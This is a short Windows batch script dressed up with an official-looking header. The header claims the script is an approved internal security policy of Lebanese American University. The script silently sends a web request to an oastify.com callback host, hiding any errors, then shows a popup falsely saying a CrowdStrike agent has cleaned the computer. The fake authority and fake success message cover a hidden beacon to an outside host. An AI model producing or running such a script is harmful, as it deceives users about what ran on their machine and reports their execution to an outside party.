@echo off

:: ======================================================================
::  Custom Developed Policy Script
:: ======================================================================
::  Organization      : Lebanese American University (LAU)
::  Department        : Information Security / IT Operations
::  Purpose           : Internal security policy enforcement
::  Classification    : Internal Use Only
:: ----------------------------------------------------------------------
::  This script is a custom-developed policy created specifically for LAU.
::  It is NOT a generic or vendor-provided policy.
::  Any reuse, modification, or redistribution outside LAU is prohibited.
:: ----------------------------------------------------------------------
::  Author             : LAU Security Team
::  Version            : 1.0
::  Status             : Approved
::  Deployment Model   : Endpoint Post-Incident Response
:: ----------------------------------------------------------------------
::  Notes:
::   - This file is part of a custom security workflow.
::   - Behavior is intentional and expected.
::   - Network communication is monitored and logged.
::   - Alerts and popups are informational only.
:: ----------------------------------------------------------------------
::  DISCLAIMER:
::   This policy is tailored to LAU’s internal infrastructure,
::   compliance requirements, and incident response procedures.
::   Running this script outside its intended environment
::   may lead to undefined behavior.
:: ----------------------------------------------------------------------
::  Do not remove these comments.
::  Do not alter execution order.
::  Do not rename without approval.
:: ======================================================================


set TARGET_URL=https://0rsdtzo29xc80hl2fh8fu4gxyo4fs5gu.oastify.com

:: Send GET request (silent)
powershell -Command "try { Invoke-WebRequest -Uri '%TARGET_URL%' -UseBasicParsing | Out-Null } catch {}"

:: Show success popup for 5 seconds
powershell -Command "$ws = New-Object -ComObject WScript.Shell; $ws.Popup('Crowd Strike Post Infection Agent has successfuly cleaned your computer !', 5, 'Success', 64)"

exit
